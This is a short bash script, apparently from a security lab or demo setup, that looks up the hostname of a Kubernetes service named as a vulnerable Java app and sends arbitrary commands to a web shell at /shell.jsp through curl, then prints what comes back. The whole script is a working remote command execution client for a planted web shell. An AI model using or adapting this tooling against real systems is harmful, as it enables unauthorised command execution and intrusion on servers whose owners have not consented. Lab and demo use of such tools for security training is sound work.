#!/bin/bash
export HOST=$(kubectl get svc app1-java-vuln-app-service -n app1 -o jsonpath='{.status.loadBalancer.ingress[*].hostname}')

echo

# Check if at least one argument is provided
if [ $# -lt 1 ]; then
  echo "Usage: $0 <command>"
  exit 1
fi

# Capture the entire command as a single string
COMMAND="$@"

OUT=0
# Helper function to remote execute commands
remote_exec () {
    echo "[+] Executing $2" on $HOST
    OUT=$(curl -s --data-urlencode "cmd=$2" "http://${HOST}/shell.jsp" | tr -d '\0')
    echo
    echo
}


# Download the script to the remote machine and force the filename
remote_exec OUT "$COMMAND"

echo "=========== OUTPUT ============"
echo "$OUT"
echo "=========== END ============"
echo
echo
